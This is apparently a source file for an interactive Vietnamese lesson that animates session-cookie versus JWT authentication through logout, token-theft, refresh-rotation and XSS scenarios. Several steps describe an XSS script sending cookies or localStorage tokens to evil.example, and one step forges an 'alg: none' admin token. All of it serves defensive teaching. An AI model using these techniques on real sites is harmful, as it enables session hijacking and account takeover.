        log: [log.warn(`kẻ lạ: GET /me Cookie: sid=${SID_S}`), log.ok('Redis (nil) → 401')],
      },
      () => {
        s.clock = '10:06';
        send('X', 'A', 'GET /me + sid cũ', 'danger');
        send('A', 'D', `GET sess:${SID_S}`, 'hw');
        send('D', 'A', '(nil)', 'danger');
        send('A', 'X', '401', 'ok');
        s.checks = [
          { t: 'có cookie sid', ok: true },
          { t: 'Redis có key', ok: false },
        ];
        s.verdict = { text: 'bản sao đã vô dụng', tone: 'ok' };
      },
    );
    r.step(
      {
        title: 'Đăng xuất mọi thiết bị / đổi mật khẩu',
        note: (
          <p>
            Lúc đăng nhập, server đã ghi sid vào tập <code>user:7:sessions</code>. Khi user đổi mật khẩu hoặc bấm "đăng xuất khỏi mọi thiết bị",
            server đọc tập đó và xoá hết các phiên. Admin khoá tài khoản cũng dùng đúng cơ chế này. Với JWT, việc này khó hơn nhiều (đổi cơ
            chế trong Inputs để so sánh).
          </p>
        ),
        code: 'session:@all',
        log: log.app('SMEMBERS user:7:sessions → DEL tất cả'),
      },
      () => {
        send('A', 'D', 'SMEMBERS → DEL tất cả', 'hw');
        s.store = [{ k: 'user:7:sessions', v: '{}', t: '(rỗng)' }];
        s.checks = [];
      },
    );
  }

  if (sc === 'logout' && J) {
    r.step(
      {
        title: 'Logout: huỷ refresh token, frontend xoá access token',
        note: (
          <p>
            User bấm Đăng xuất lúc 10:05. Server huỷ họ refresh token F1 trong DB (refresh chết ngay), frontend xoá access token khỏi{' '}
            {LOCAL ? 'localStorage' : 'bộ nhớ'}. Có vẻ xong? Nhưng access token T1 thì server <b>không có gì để xoá</b>: nó không lưu ở đâu cả.
          </p>
        ),
        code: 'jwt:@logoutrt',
        log: [log.net('→ POST /auth/logout'), log.app('refresh family F1 → revoked'), log.ok('← 204')],
      },
      () => {
        s.clock = '10:05';
        send('B', 'A', 'POST /auth/logout', 'app');
        send('A', 'D', 'revoke họ F1', 'hw');
        send('A', 'B', '204', 'ok');
        s.store = [{ k: 'rt1 · 9f2c…', v: 'F1', t: 'revoked', tone: 'danger' }];
        s.jar = [];
        s.checks = [];
        s.verdict = null;
      },
    );
    r.step(
      {
        title: 'Bản sao access token vẫn dùng được tới 10:15!',
        note: (
          <>
            <p>
              Kẻ nào đó đã có bản sao T1 (lộ qua log, proxy, hay XSS trước đó). Lúc 10:06 hắn gọi API: chữ ký đúng, exp còn 9 phút, server trả{' '}
              <b>200</b>. Server không phân biệt được: JWT hợp lệ là hợp lệ.
            </p>
            <p>
              Đây là điểm yếu cốt lõi của token tự chứa: <b>không thu hồi được trước hạn</b>. Ai đặt access token sống 30 ngày cho đỡ phải làm
              refresh là đang mở cửa 30 ngày.
            </p>
          </>
        ),
        code: 'jwt:@verify',
        log: [log.warn('kẻ lạ: GET /me Bearer T1 (sau logout)'), log.warn('← 200: chữ ký đúng, chưa hết hạn')],
      },
      () => {
        s.clock = '10:06';
        send('X', 'A', 'GET /me + Bearer (T1)', 'danger');
        send('A', 'X', '200 {"id":7}', 'danger');
        s.checks = [
          { t: 'chữ ký khớp', ok: true },
          { t: 'exp 10:15 > 10:06', ok: true },
        ];
        s.mid = jwtCard('T1', 'vẫn hợp lệ: server không có gì để xoá', 'danger');
        s.verdict = { text: 'đã logout nhưng token vẫn sống', tone: 'danger' };
      },
    );
    r.step(
      {
        title: 'Cách chữa: denylist theo jti trong Redis',
        note: (
          <>
            <p>
              Logout đúng cách: ngoài huỷ refresh, server ghi <code>deny:a1f3</code> (jti của T1) vào Redis với hạn <code>EXAT</code> = đúng lúc
              T1 hết hạn. Sau 10:15 key tự biến mất, vì lúc đó token đã chết tự nhiên. Denylist vì thế luôn nhỏ.
            </p>
            <p>
              Cách khác: lưu <code>token_version</code> trong bảng user, đưa vào payload; đổi mật khẩu thì tăng version, token cũ không khớp. Cả
              hai đều cần một lần tra cứu mỗi request.
            </p>
          </>
        ),
        code: 'jwt:@deny',
        log: log.app('SET deny:a1f3 1 EXAT 1795922100 (10:15)'),
      },
      () => {
        send('A', 'D', 'SET deny:a1f3 EXAT 10:15', 'hw');
        s.store = [...s.store, { k: 'deny:a1f3', v: '1', t: 'tới 10:15', tone: 'danger' }];
        s.checks = [];
        s.verdict = null;
      },
    );
    r.step(
      {
        title: 'Bản sao bị chặn: jti nằm trong denylist → 401',
        note: (
          <p>
            Kẻ giữ bản sao thử lại. Chữ ký vẫn đúng, exp vẫn còn, nhưng bước kiểm <code>deny:a1f3</code> trên Redis trả 1: <b>401
            token_revoked</b>.
          </p>
        ),
        code: 'jwt:@denycheck',
        log: [log.app('EXISTS deny:a1f3 → 1'), log.ok('← 401 token_revoked')],
      },
      () => {
        s.clock = '10:07';
        send('X', 'A', 'GET /me + Bearer (T1)', 'danger');
        send('A', 'D', 'EXISTS deny:a1f3', 'hw');
        send('D', 'A', '1', 'hw');
        send('A', 'X', '401 token_revoked', 'ok');
        s.checks = [
          { t: 'chữ ký khớp', ok: true },
          { t: 'exp còn hạn', ok: true },
          { t: 'jti không bị chặn', ok: false },
        ];
        s.mid = jwtCard('T1', 'chữ ký ✓ · exp ✓ · nhưng jti a1f3 bị chặn ✗', 'danger');
        s.verdict = { text: 'đã thu hồi', tone: 'ok' };
      },
    );
    r.step(
      {
        title: 'Cái giá: lại phải hỏi Redis mỗi request',
        note: (
          <p>
            Để thu hồi được, mỗi request lại phải tra Redis, giống hệt session. "JWT stateless" chỉ thật sự stateless khi bạn chấp nhận một cửa
            sổ rủi ro bằng thời hạn token. Thực tế người ta cân bằng: access token 5–15 phút, refresh token xoay vòng lưu ở DB, denylist chỉ dùng
            cho sự kiện nghiêm trọng (logout, đổi mật khẩu, khoá tài khoản).
          </p>
        ),
        log: log.app('trade-off: cửa sổ rủi ro ↔ một lần tra cứu mỗi request'),
      },
      () => {
        s.checks = [];
      },
    );
  }

  if (sc === 'xss') {
    r.step(
      {
        title: 'Lỗ XSS: script lạ chạy trong trang của shop',
        note: (
          <p>
            Kẻ tấn công đăng một review chứa <code>&lt;script&gt;</code>. Trang hiển thị review quên escape HTML (bài{' '}
            <a href="#/lesson/web-security">Bảo mật web</a>), nên script chạy trong trình duyệt nạn nhân <b>với cùng origin</b> shop.vn. Nó làm
            được mọi thứ code frontend của bạn làm được. Câu hỏi là: nó lấy được gì mang đi?
          </p>
        ),
        code: at('browser.js', 'new Image().src'),
        log: [log.warn('evil: POST /reviews "<script>…</script>"'), log.warn('nạn nhân mở trang review → script chạy')],
      },
      () => {
        s.clock = '10:05';
        send('X', 'A', 'review chứa <script>', 'danger');
        send('A', 'B', 'trang review (có script)', 'danger');
        s.checks = [];
        s.verdict = null;
      },
    );

    if (!J || !LOCAL) {
      r.step(
        {
          title: J ? 'Script tìm token: localStorage rỗng, cookie rt là HttpOnly' : 'document.cookie không thấy sid (HttpOnly)',
          note: J ? (
            <p>
              <code>localStorage</code> trống. <code>document.cookie</code> không chứa <code>rt</code> vì nó HttpOnly. Access token nằm trong một
              biến trong closure của app, script lạ không có đường đọc trực tiếp. Kẻ tấn công không mang được <b>thứ gì sống lâu</b> về máy hắn.
            </p>
          ) : (
            <p>
              Script gửi <code>document.cookie</code> về evil.example, nhưng chuỗi đó không chứa <code>sid</code>: cookie HttpOnly bị giấu khỏi
              JavaScript. Kẻ tấn công không mang được phiên đăng nhập về máy hắn.
            </p>
          ),
          code: at('browser.js', 'new Image().src'),
          log: log.ok('evil.example nhận: "" (không có token)'),
        },
        () => {
          send('B', 'X', J ? 'gửi trộm: {} (không có gì)' : 'gửi trộm document.cookie = ""', 'ok');
          s.jar = s.jar.map((j) => ({ ...j, hot: true }));
          s.checks = [
            { t: 'HttpOnly che token', ok: true },
            { t: 'localStorage trống', ok: true },
          ];
          s.verdict = { text: 'không đánh cắp được token', tone: 'ok' };
        },
      );
      if (J) {
        r.step(
          {
            title: 'Tự chế JWT "alg: none" với role admin → 401',
            note: (
              <>
                <p>
                  Không trộm được, hắn thử tự làm token: header <code>{'{"alg":"none"}'}</code>, payload <code>role: "admin"</code>, không chữ
                  ký. Vài thư viện đời cũ từng chấp nhận kiểu này. Ở đây server chỉ cho phép đúng HS256 (danh sách thuật toán hợp lệ khi verify), nên
                  bị từ chối ngay.
                </p>
                <p>Tự ký bằng một secret đoán bừa cũng vô ích: không có SECRET thật thì không tạo ra chữ ký khớp. Vì vậy SECRET phải dài, ngẫu nhiên.</p>
              </>
            ),
            code: 'jwt:@verify',
            log: [log.warn('evil: GET /admin Bearer eyJhbGciOiJub25l…'), log.ok('← 401 invalid_token (alg không được phép)')],
          },
          () => {
            send('X', 'A', 'Bearer alg:none, role:admin', 'danger');
            send('A', 'X', '401 invalid algorithm', 'ok');
            s.mid = jwtCard('NONE', 'alg "none" không nằm trong ["HS256"] → từ chối', 'ok', 'Token tự chế của kẻ tấn công');
            s.checks = [{ t: 'alg = HS256', ok: false }];
            s.verdict = { text: 'giả mạo thất bại', tone: 'ok' };
          },
        );
      }
      r.step(
        {
          title: 'Nhưng script vẫn gọi API ngay trong trình duyệt nạn nhân',
          note: (
            <>
              <p>
                HttpOnly ngăn <b>đánh cắp</b>, không ngăn <b>lạm dụng tại chỗ</b>. Script chạy cùng origin có thể gọi{' '}
                <code>POST /me/address</code> {J ? 'qua chính hàm fetch đã gắn token của app' : 'và trình duyệt vẫn tự kèm cookie'}. Request này
                hợp lệ trong mắt server.
              </p>
              <p>
                Khác biệt là thời gian: thiệt hại chỉ kéo dài khi nạn nhân còn mở trang. Thuốc chữa thật là <b>không có XSS</b>: escape output,
                Content-Security-Policy chặn script lạ, kiểm duyệt thư viện bên thứ ba.
              </p>
            </>
          ),
          code: J ? at('browser.js', 'Authorization: `Bearer') : at('browser.js', 'await fetch("/me", { credentials: "include" })'),
          log: [log.warn('script: POST /me/address (trong trình duyệt nạn nhân)'), log.warn('← 200 (server không phân biệt được)')],
        },
        () => {
          send('B', 'A', 'POST /me/address (do script)', 'danger');
          send('A', 'B', '200', 'danger');
          s.checks = [{ t: J ? 'Bearer hợp lệ' : 'cookie hợp lệ', ok: true }];
          s.verdict = { text: 'bị lạm dụng khi trang còn mở', tone: 'danger' };
        },
      );
      r.step(
        {
          title: J ? 'Đóng tab: kẻ tấn công không còn gì' : 'Phát hiện bất thường → xoá phiên là xong',
          note: J ? (
            <p>
              Nạn nhân đóng tab: access token trong bộ nhớ biến mất, script lạ ngừng chạy. Lần sau mở lại, app gọi <code>/auth/refresh</code> (cookie
              rt tự đi kèm) để lấy access token mới. Kẻ tấn công không có refresh token nên không thể quay lại.
            </p>
          ) : (
            <p>
              Hệ thống chống gian lận thấy địa chỉ bị đổi bất thường, gọi <code>/logout-all</code> cho user 7: mọi session bị xoá khỏi Redis,
              request kế tiếp của script nhận 401. Với session, phản ứng sự cố là một lệnh <code>DEL</code>.
            </p>
          ),
          code: J ? at('browser.js', 'await fetch("/auth/refresh", { method: "POST", credentials: "include" })') : 'session:@all',
          log: J ? log.ok('tab đóng → access token trong RAM biến mất') : [log.app('DEL sess:* của user 7'), log.ok('script: ← 401')],
        },
        () => {
          s.clock = '10:12';
          if (J) {
            s.jar = s.jar.filter((j) => j.where !== 'bộ nhớ JS').map((j) => ({ ...j, hot: false }));
            s.checks = [];
            s.verdict = { text: 'không còn credential nào bị lộ', tone: 'ok' };
          } else {
            send('A', 'D', 'DEL mọi sess của user 7', 'hw');
            send('B', 'A', 'script: POST … + cookie', 'danger');
            send('A', 'B', '401', 'ok');
            s.store = [{ k: 'user:7:sessions', v: '{}', t: '(rỗng)' }];
            s.mid = sessCard('Redis: (nil), đã bị thu hồi', 'danger');
            s.checks = [{ t: 'Redis có key', ok: false }];
            s.verdict = { text: 'đã cắt phiên', tone: 'ok' };
          }
        },
      );
    } else {
      /* JWT + localStorage */
      r.step(
        {
          title: 'Script đọc localStorage: lấy cả access lẫn refresh token',
          note: (
            <p>
              <code>JSON.stringify(localStorage)</code> chứa nguyên văn access token và refresh token. Một dòng script gửi chúng về evil.example.
              Giờ kẻ tấn công có thể dùng chúng <b>từ máy của hắn</b>, kể cả khi nạn nhân đã đóng trình duyệt.
            </p>
          ),
          code: at('browser.js', 'new Image().src'),
          log: log.warn('evil.example nhận: token=eyJ…, refresh=rt1'),
        },
        () => {
          send('B', 'X', 'gửi trộm token + refresh (rt1)', 'danger');
          s.jar = s.jar.map((j) => ({ ...j, hot: true }));
          s.checks = [{ t: 'JS đọc được token', ok: false }];
          s.verdict = { text: 'token đã bị đánh cắp', tone: 'danger' };
        },
      );
      r.step(
        {
          title: 'Kẻ tấn công gọi API từ máy hắn → 200',
          note: (
            <p>
              <code>GET /me</code> với token trộm được: chữ ký đúng, còn hạn, server trả <b>200</b>. Không có gì gắn token với trình duyệt của nạn
              nhân (IP, thiết bị). Token là "bearer": ai cầm là người đó.
            </p>
          ),
          code: 'jwt:@verify',
          log: [log.warn('evil: GET /me Bearer T1'), log.warn('← 200 {"id":7}')],
        },
        () => {
          s.clock = '10:06';
          send('X', 'A', 'GET /me + Bearer (T1)', 'danger');
          send('A', 'X', '200 {"id":7}', 'danger');
          s.checks = [
            { t: 'chữ ký khớp', ok: true },
            { t: 'exp còn hạn', ok: true },
          ];
          s.verdict = { text: 'kẻ tấn công đang là user 7', tone: 'danger' };
        },
      );
      r.step(
        {
          title: 'Thử sửa role thành admin → chữ ký sai → 401',
          note: (
            <p>
              Tham lam hơn, hắn sửa payload thành <code>"role":"admin"</code> và giữ nguyên chữ ký cũ. Server tính lại HMAC trên payload mới, ra
              một chữ ký khác hẳn: <b>401</b>. Chữ ký bảo vệ <b>tính toàn vẹn</b>: đọc được, dùng lại được, nhưng không sửa được.
            </p>
          ),
          code: 'jwt:@verify',
          log: [log.warn('evil: GET /admin Bearer (role=admin)'), log.ok('← 401 invalid signature')],
        },
        () => {
          send('X', 'A', 'Bearer (sửa role=admin)', 'danger');
          send('A', 'X', '401 invalid signature', 'ok');
          s.mid = jwtCard('FORGED', 'HMAC(header.payload mới) ≠ chữ ký → từ chối', 'ok', 'Token bị sửa payload');
          s.checks = [{ t: 'chữ ký khớp', ok: false }];
          s.verdict = { text: 'không sửa được token', tone: 'ok' };
        },
      );
      r.step(
        {
          title: 'Hắn refresh trước bằng rt1 → nhận rt2',
          note: (
            <p>
              10:16, access token sắp vô dụng, hắn dùng rt1 trộm được để refresh. Server chưa biết gì: rt1 hợp lệ, chưa dùng. Nó đánh dấu rt1 đã
              dùng và trao cho <b>kẻ tấn công</b> rt2 cùng access token mới. Nếu không có rotation, hắn có thể làm vậy suốt 14 ngày.
            </p>
          ),
          code: 'jwt:@find,@revoked,@reuse,@used,@rotate',
          log: [log.warn('evil: POST /auth/refresh (rt1)'), log.app('rt1 → used, cấp rt2 (F1)')],
        },
        () => {
          s.clock = '10:16';
          send('X', 'A', 'POST /auth/refresh (rt1)', 'danger');
          send('A', 'D', 'rt1 → used; lưu rt2', 'hw');
          send('A', 'X', '200 {T2} + rt2', 'danger');
          s.store = [
            { k: 'rt1 · 9f2c…', v: 'F1', t: 'used', tone: 'muted' },
            { k: 'rt2 · 41ab…', v: 'F1', t: 'active (kẻ xấu)', tone: 'danger' },
          ];
          s.mid = jwtCard('T2', 'token mới, nằm trong tay kẻ tấn công', 'danger');
          s.checks = [];
          s.verdict = { text: 'kẻ tấn công giữ rt2', tone: 'danger' };
        },
      );
      r.step(
        {
          title: 'Nạn nhân refresh bằng rt1 → phát hiện dùng lại, huỷ cả họ F1',
          note: (
            <>
              <p>
                Ít phút sau, app của nạn nhân cũng refresh bằng rt1 (nó không biết đã bị trộm). rt1 đã ở trạng thái <b>used</b>: một refresh token
                chỉ được dùng một lần, việc nó xuất hiện lần hai nghĩa là có <b>hai người</b> đang giữ nó.
              </p>
              <p>
                Server không biết ai là thật nên huỷ <b>cả họ F1</b>, kể cả rt2 trong tay kẻ tấn công. Nạn nhân phải đăng nhập lại (phiền một
                chút), kẻ tấn công mất quyền refresh.
              </p>
            </>
          ),
          code: 'jwt:@reuse',
          log: [log.net('nạn nhân: POST /auth/refresh (rt1)'), log.warn('rt1 đã used → reuse! revoke family F1'), log.warn('← 401 refresh_reuse_detected')],
        },
        () => {
          s.clock = '10:20';
          send('B', 'A', 'POST /auth/refresh (rt1)', 'app');
          send('A', 'D', 'rt1 used → huỷ họ F1', 'hw');
          send('A', 'B', '401 reuse_detected', 'danger');
          s.store = [
            { k: 'rt1 · 9f2c…', v: 'F1', t: 'revoked', tone: 'danger' },
            { k: 'rt2 · 41ab…', v: 'F1', t: 'revoked', tone: 'danger' },
          ];
          s.checks = [{ t: 'rt1 chưa dùng', ok: false }];
          s.verdict = { text: 'phát hiện token bị trộm', tone: 'ok' };
        },
      );
      r.step(
        {
          title: 'Kẻ tấn công dùng rt2 → 401. Nhưng T2 còn sống tới 10:31',
          note: (
            <p>
              Lần refresh kế tiếp của hắn bằng rt2 bị từ chối: họ F1 đã bị huỷ. Tuy nhiên access token T2 (hết hạn 10:31) vẫn dùng được thêm vài
              phút, vì JWT không thu hồi được trừ khi có denylist. Cửa sổ thiệt hại = thời hạn access token. Bài học: đừng để token trong
              localStorage, và giữ access token thật ngắn.
            </p>
          ),
          code: 'jwt:@revoked',
          log: [log.warn('evil: POST /auth/refresh (rt2)'), log.ok('← 401 invalid_refresh'), log.warn('T2 vẫn hợp lệ tới 10:31')],
        },
        () => {
          s.clock = '10:25';
          send('X', 'A', 'POST /auth/refresh (rt2)', 'danger');
          send('A', 'X', '401 invalid_refresh', 'ok');
          s.checks = [{ t: 'rt2 còn hiệu lực', ok: false }];
          s.verdict = { text: 'cửa sổ rủi ro: tới 10:31', tone: 'danger' };
        },
      );
    }
  }

  /* ---------- Tổng kết ---------- */
  const sumNote: Record<Scenario, string> = {
    normal: J
      ? 'Access token ngắn hạn kiểm bằng chữ ký, không chạm DB; refresh token dài hạn xoay vòng mỗi lần dùng.'
      : 'Server giữ phiên trong Redis, cookie chỉ là chìa khoá ngẫu nhiên; hết hạn và gia hạn đều do server quyết.',
    logout: J
      ? 'JWT không thu hồi được trước hạn; muốn thu hồi phải thêm denylist (lại có trạng thái) hoặc chấp nhận cửa sổ bằng thời hạn token.'
      : 'Session thu hồi tức thì: DEL một key là mọi bản sao cookie vô dụng.',
    xss: LOCAL
      ? 'Token trong localStorage bị XSS lấy đi trọn vẹn; rotation giúp phát hiện và cắt refresh, nhưng access token vẫn sống tới khi hết hạn.'
      : 'Cookie HttpOnly khiến XSS không mang được credential đi, nhưng vẫn lạm dụng được khi trang còn mở: phải chặn XSS từ gốc.',
  };
  r.step(
    {
      title: `Tổng kết: ${J ? 'JWT' : 'session'}${sc === 'logout' ? ' và đăng xuất' : sc === 'xss' ? ' khi bị XSS' : ''}`,
      note: (
        <>
          <p>{sumNote[sc]}</p>
          <p>
            Không có lựa chọn "tốt nhất": web app một domain thường hợp với session cookie; nhiều service, mobile, API cho bên thứ ba hợp với JWT
            ngắn hạn + refresh xoay vòng. Thử đổi <b>cơ chế</b>, <b>kịch bản</b> và <b>nơi lưu token</b> trong Inputs để so sánh.
          </p>
        </>
      ),
      log: log.ok('xong'),
    },
    () => {
      s.checks = [];
    },
  );

  return r.frames;
}

/* ---------------- Hiển thị ---------------- */

const LX: Record<Lane, number> = { B: 75, A: 225, D: 375, X: 520 };
const TOP = 112;
const ROW = 31;
const WIN = 10;

const mono11: CSSProperties = { fontFamily: 'var(--mono)', fontSize: 11, lineHeight: 1.5, whiteSpace: 'pre', overflow: 'hidden' };

function View({ frame, inputs }: ViewProps<S>) {
  const s = frame.state;
  const J = inputs.mech === 'jwt';
  const vis = s.msgs.slice(-WIN);
  const last = s.msgs[s.msgs.length - 1]?.id;
  const cell: CSSProperties = { padding: '2px 6px', whiteSpace: 'nowrap' };
  return (
    <Stage label="Session vs JWT">
      {/* Làn */}
      <Box x={LX.B - 62} y={14} w={124} h={50} title="Trình duyệt" sub="nạn nhân: user 7" tone="app" />
      <Box x={LX.A - 62} y={14} w={124} h={50} title="API server" sub="api.shop.vn" tone="kernel" />
      <Box x={LX.D - 62} y={14} w={124} h={50} title={J ? 'DB + Redis' : 'Redis'} sub={J ? 'refresh, denylist' : 'kho phiên'} tone="hw" />
      <Box x={LX.X - 62} y={14} w={124} h={50} title="evil.example" sub="kẻ tấn công" tone="danger" dim={!s.xOn} dashed />
      {(Object.keys(LX) as Lane[]).map((l) => (
        <line
          key={l}
          x1={LX[l]}
          x2={LX[l]}
          y1={66}
          y2={434}
          style={{ stroke: 'var(--line-2)', strokeDasharray: '4 5', opacity: l === 'X' && !s.xOn ? 0.4 : 1 }}
        />
      ))}
      {vis.map((m, i) => {
        const dir = LX[m.to] > LX[m.from] ? 1 : -1;
        return (
          <Mover key={m.id} x={0} y={TOP + i * ROW}>
            <Wire from={[LX[m.from] + 4 * dir, 0]} to={[LX[m.to] - 4 * dir, 12]} arrow="end" tone={m.tone} label={m.text} active={m.id === last} />
          </Mover>
        );
      })}

      {/* Trình duyệt giữ gì */}
      <Html x={598} y={14} w={346} h={124}>
        <div className="minitable tone-app" style={{ height: '100%', boxSizing: 'border-box' }}>
          <div className="minitable-title">Trình duyệt đang giữ gì?</div>
          <table>
            <thead>
              <tr>
                <th style={cell}>nơi lưu</th>
                <th style={cell}>tên</th>
                <th style={cell}>giá trị</th>
                <th style={cell}>JS đọc?</th>
              </tr>
            </thead>
            <tbody>
              {s.jar.length === 0 ? (
                <tr>
                  <td colSpan={4} className="minitable-empty">
                    (chưa có gì)
                  </td>
                </tr>
              ) : (
                s.jar.map((j, i) => (
                  <tr
                    key={i}
                    style={{
                      background: j.hot ? `color-mix(in srgb, var(--c-${j.js ? 'danger' : 'ok'}) 24%, transparent)` : undefined,
                    }}
                  >
                    <td style={cell}>{j.where}</td>
                    <td style={cell}>{j.name}</td>
                    <td style={cell}>{j.value}</td>
                    <td style={{ ...cell, color: j.js ? 'var(--c-danger)' : 'var(--c-ok)', fontWeight: 700 }}>{j.js ? 'CÓ' : 'không'}</td>
                  </tr>
                ))
              )}
            </tbody>
          </table>
        </div>
      </Html>

      {/* Giải mã */}
      <Html x={598} y={146} w={346} h={204}>
        {s.mid ? (
          <div className={`minitable tone-${s.mid.tone}`} style={{ height: '100%', boxSizing: 'border-box' }}>
            <div className="minitable-title">{s.mid.title}</div>
            <div style={{ padding: '3px 8px' }}>
              {s.mid.lines.map((l, i) => (
                <div key={i} style={{ ...mono11, minHeight: 16, color: l.tone ? `var(--c-${l.tone})` : undefined }}>
                  {l.t}
                </div>
              ))}
            </div>
          </div>
        ) : (
          <div className="minitable tone-muted" style={{ height: '100%', boxSizing: 'border-box' }}>
            <div className="minitable-title">{J ? 'Access token (JWT)' : 'Session'}</div>
            <div style={{ padding: '6px 8px', color: 'var(--muted)' }}>(chưa đăng nhập)</div>
          </div>
        )}
      </Html>

      {/* Kho phía server */}
      <Html x={598} y={358} w={346} h={174}>
        <div className="minitable tone-hw" style={{ height: '100%', boxSizing: 'border-box' }}>
          <div className="minitable-title">{J ? 'Phía server: refresh_tokens + denylist' : 'Phía server: Redis'}</div>
          <table>
            <thead>
              <tr>
                <th style={cell}>{J ? 'token (hash)' : 'key'}</th>
                <th style={cell}>{J ? 'họ' : 'value'}</th>
                <th style={cell}>{J ? 'trạng thái' : 'TTL'}</th>
              </tr>
            </thead>
            <tbody>
              {s.store.length === 0 ? (
                <tr>
                  <td colSpan={3} className="minitable-empty">
                    {J ? '(access token không được lưu ở đâu cả)' : '(trống)'}
                  </td>
                </tr>
              ) : (
                s.store.map((x, i) => (
                  <tr key={i}>
                    <td style={cell}>{x.k}</td>
                    <td style={cell}>{x.v}</td>
                    <td style={{ ...cell, color: x.tone && x.tone !== 'hw' ? `var(--c-${x.tone})` : undefined, fontWeight: x.tone === 'danger' ? 700 : 400 }}>
                      {x.t}
                    </td>
                  </tr>
                ))
              )}
            </tbody>
          </table>
        </div>
      </Html>

      {/* Đồng hồ + kiểm tra */}
      <Html x={14} y={442} w={570} h={90}>
        <div className={`minitable tone-${s.verdict?.tone ?? 'muted'}`} style={{ height: '100%', boxSizing: 'border-box', padding: '5px 10px' }}>
          <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
            <span style={{ fontFamily: 'var(--mono)', fontSize: 13, fontWeight: 700 }}>⏱ {s.clock}</span>
            <span style={{ color: 'var(--muted)' }}>{J ? 'access token sống 15 phút, refresh 14 ngày' : 'phiên: 30 phút không hoạt động'}</span>
            {s.verdict && (
              <span style={{ marginLeft: 'auto', fontWeight: 700, color: `var(--c-${s.verdict.tone})` }}>{s.verdict.text}</span>
            )}
          </div>
          <div style={{ display: 'flex', flexWrap: 'wrap', gap: 6, marginTop: 6, alignItems: 'center' }}>
            <span style={{ color: 'var(--muted)' }}>Kiểm tra ở bước này:</span>
            {s.checks.length === 0 && <span style={{ color: 'var(--muted)' }}>(không có)</span>}
            {s.checks.map((c, i) => (
              <span
                key={i}
                style={{
                  fontFamily: 'var(--mono)',
                  fontSize: 11.5,
                  padding: '1px 8px',
                  borderRadius: 9,
                  border: `1.5px solid var(--c-${c.ok ? 'ok' : 'danger'})`,
                  color: `var(--c-${c.ok ? 'ok' : 'danger'})`,
                }}
              >
                {c.ok ? '✓' : '✗'} {c.t}
              </span>
            ))}
          </div>
        </div>
      </Html>
    </Stage>
  );
}

/* ---------------- Giải thích ---------------- */

function Explain() {
  return (
    <>
      <h2>Vấn đề cần giải</h2>
      <p>
        HTTP không có trạng thái: server không tự biết request này đến từ người vừa đăng nhập. Sau bước xác thực (mật khẩu, OTP, đăng nhập
        Google...), server phải trao cho client một <b>credential</b> để gửi kèm mọi request sau, và phải kiểm credential đó nhanh, an toàn, thu
        hồi được khi cần.
      </p>

      <h2>Hai cách làm</h2>
      <table>
        <thead>
          <tr>
            <th></th>
            <th>Session id + kho phiên</th>
            <th>JWT (token tự chứa)</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>Client giữ</td>
            <td>chuỗi ngẫu nhiên 128–256 bit</td>
            <td>header.payload.signature (vài trăm byte)</td>
          </tr>
          <tr>
            <td>Server giữ</td>
            <td>dữ liệu phiên (Redis, DB)</td>
            <td>chỉ secret/khoá ký</td>
          </tr>
          <tr>
            <td>Kiểm mỗi request</td>
            <td>1 lần tra Redis (~0.2–1 ms)</td>
            <td>tính HMAC/kiểm chữ ký (µs), không I/O</td>
          </tr>
          <tr>
            <td>Thu hồi (logout, khoá tài khoản)</td>
            <td>tức thì: DEL key</td>
            <td>không được trước exp, trừ khi thêm denylist / token_version</td>
          </tr>
          <tr>
            <td>Nhiều service kiểm chung</td>
            <td>mọi service phải truy cập kho phiên</td>
            <td>mỗi service tự kiểm bằng public key (RS256/ES256)</td>
          </tr>
          <tr>
            <td>Phù hợp</td>
            <td>web app một domain, cần thu hồi chặt</td>
            <td>microservices, mobile, API cho bên thứ ba, SSO</td>
          </tr>
        </tbody>
      </table>

      <h2>JWT dưới kính lúp</h2>
      <pre>
        <code>{`base64url({"alg":"HS256","typ":"JWT"})            ← header
.base64url({"sub":"7","role":"user","jti":"a1f3",
            "iat":1795921200,"exp":1795922100})   ← payload (claims)
.base64url(HMAC-SHA256(header + "." + payload, SECRET))  ← chữ ký`}</code>
      </pre>
      <ul>
        <li>
          <b>Ký, không mã hoá</b>: ai cũng đọc được payload. Không chứa dữ liệu nhạy cảm.
        </li>
        <li>
          Luôn khai báo <code>algorithms</code> khi verify, chặn <code>alg: none</code> và trò lừa đổi RS256 sang HS256.
        </li>
        <li>
          Kiểm đủ <code>exp</code>, và với token từ bên khác thì kiểm cả <code>iss</code>, <code>aud</code> (bài{' '}
          <a href="#/lesson/oauth2-oidc">OAuth2 & OIDC</a>).
        </li>
        <li>HS256 dùng một secret chung (ai kiểm được thì cũng ký được). RS256/ES256 tách khoá: chỉ auth server ký, mọi service kiểm bằng public key.</li>
      </ul>

      <h2>Access token + refresh token xoay vòng</h2>
      <ol>
        <li>Access token sống ngắn (5–15 phút), gửi kèm mọi request, kiểm bằng chữ ký.</li>
        <li>Refresh token sống dài (ngày–tuần), chỉ gửi tới <code>/auth/refresh</code>, server lưu <b>hash</b> của nó trong DB.</li>
        <li>Mỗi lần refresh: đánh dấu token cũ đã dùng, cấp token mới cùng "họ" (family).</li>
        <li>Token đã dùng xuất hiện lại → có hai người đang giữ nó → huỷ cả họ, buộc đăng nhập lại.</li>
      </ol>

      <h2>Cookie hay localStorage?</h2>
      <table>
        <thead>
          <tr>
            <th></th>
            <th>Cookie HttpOnly; Secure; SameSite</th>
            <th>localStorage / sessionStorage</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>XSS đọc được?</td>
            <td>không</td>
            <td>có, trọn vẹn</td>
          </tr>
          <tr>
            <td>CSRF?</td>
            <td>có nguy cơ, SameSite=Lax/Strict chặn phần lớn; thêm CSRF token nếu cần</td>
            <td>không (phải tự gắn header)</td>
          </tr>
          <tr>
            <td>Gửi tới domain khác (API khác origin)</td>
            <td>khác origin cần CORS + credentials; chỉ khác site mới cần SameSite=None</td>
            <td>dễ</td>
          </tr>
        </tbody>
      </table>
      <p>
        Khuyến nghị cho SPA: refresh token trong cookie <code>HttpOnly; Secure; SameSite=Strict; Path=/auth</code>, access token trong bộ nhớ
        JS. Hoặc dùng mô hình BFF: backend của frontend giữ token, trình duyệt chỉ có session cookie.
      </p>

      <h2>Lỗi hay gặp</h2>
      <ul>
        <li>Access token JWT sống 7–30 ngày "cho tiện", rồi phát hiện không có cách nào đăng xuất người dùng bị lộ token.</li>
        <li>
          Lưu mật khẩu bằng MD5/SHA-256 không salt. Phải dùng bcrypt, scrypt hoặc argon2 (bài <a href="#/lesson/password-hashing">Băm mật khẩu</a>).
        </li>
        <li>Không đổi session id sau đăng nhập (session fixation).</li>
